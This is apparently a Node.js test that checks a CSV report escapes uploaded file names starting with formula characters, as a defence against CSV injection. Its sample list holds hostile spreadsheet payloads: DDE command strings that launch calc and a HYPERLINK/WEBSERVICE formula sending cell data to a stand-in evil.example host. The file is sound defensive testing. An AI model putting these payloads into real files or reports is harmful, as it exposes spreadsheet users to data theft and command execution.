'use strict';
// ASVS 5.0 V1.2.10 (CSV and formula injection: RFC 4180 escaping, and fields starting with =, +, -, @, tab or NUL are
// escaped, e.g. with a leading single quote), CWE-1236, OWASP CSV Injection: the report is a CSV download meant for
// spreadsheets, and file names are chosen by uploaders. A name that starts with a formula character must not reach
// the spreadsheet as a formula. A field is accepted when it does not start with =, +, -, @, tab, CR or NUL; the
// expected way is the original name with a single quote in front.
const test = require('node:test');
const assert = require('node:assert');
const { withService, parseCsv } = require('./_svc.js');

const NAMES = [
  '=HYPERLINK("https://evil.example/?d="&A1,"Open")',
  '+cmd|\' /C calc\'!A0',
  '-2+3+cmd|\' /C calc\'!A0',
  '@SUM(1+9)*cmd|\' /C calc\'!A0',
  '=1+1.txt',
  '＝WEBSERVICE("https://evil.example").txt',
];

test('the report does not hand formulas to spreadsheets', async () => {
  await withService(async ({ api, project, file }) => {
    const projectId = await project('Report');
    for (const name of NAMES) await file(projectId, name);
    await file(projectId, 'plain.txt');
    const res = await api.report(projectId);
    assert.strictEqual(res.status, 200, res.text);
    const rows = parseCsv(res.raw.toString('utf8'));
    assert.strictEqual(rows.length, NAMES.length + 2, 'one row per file plus the header');
    const bad = [];
    for (const row of rows.slice(1)) {
      for (const field of row) if (/^[=+\-@\t\r\u0000]/.test(field)) bad.push(JSON.stringify(field));
    }
    assert.deepStrictEqual(bad, [], `fields a spreadsheet runs as formulas:\n${bad.join('\n')}`);
    const names = rows.slice(1).map((r) => r[0]);
    assert.ok(names.includes('plain.txt'), 'a plain name is kept as it is');
    for (const name of NAMES) {
      assert.ok(names.includes(name) || names.includes(`'${name}`), `the name ${JSON.stringify(name)} is not in the report, as it is or behind a single quote`);
    }
  });
});
